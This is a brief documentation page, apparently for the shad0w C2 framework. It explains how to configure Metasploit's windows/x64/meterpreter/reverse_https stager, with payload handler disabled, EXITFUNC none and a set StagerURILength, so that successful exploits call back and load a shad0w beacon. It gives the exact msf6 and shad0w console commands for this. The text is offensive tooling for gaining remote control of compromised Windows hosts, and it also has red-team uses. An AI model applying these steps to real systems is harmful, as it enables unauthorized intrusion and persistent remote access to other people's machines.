# Catching Meterpreter Callbacks

Instead of rewriting every Metasploit exploit and auxiliary module, I figured the more sane option would be to add support for Metasploit stagers. This allows you to load a shad0w beacon instead of Meterpreter. Doing this only requires a couple of extra steps.

1. Make sure the LHOST and LPORT options point to the shad0w C2.
2. Disable the default Metasploit payload handler.
3. Set the exit function to none.
4. Set the StagerURILength. This is important so that the C2 will be able to identify a Meterpreter stager callback. It can be set to any value. but you must remember it.
5. It is only possible to stage a shad0w beacon over `reverse_https` stagers. The payload will need to be set to this.

```
msf6 > set DisablePayloadHandler true
msf6 > set EXITFUNC none
msf6 > set StagerURILength 1337
msf6 > set payload windows/x64/meterpreter/reverse_https
```

6. Set the MsfUriSize variable in shad0w to the same value as StagerURILength in Metasploit.

```
shad0w ≫ set -v MsfUriSize -d 1337
```

When the Metasploit module is ran, if it executes successfully you will be receive a shad0w beacon.

![run_exploit](https://blog.dylan.codes/content/images/2020/09/shad0w_msf_intergration.png)

![listener](http://blog.dylan.codes/content/images/2020/09/shad0w_msf_shad0w-2.png)
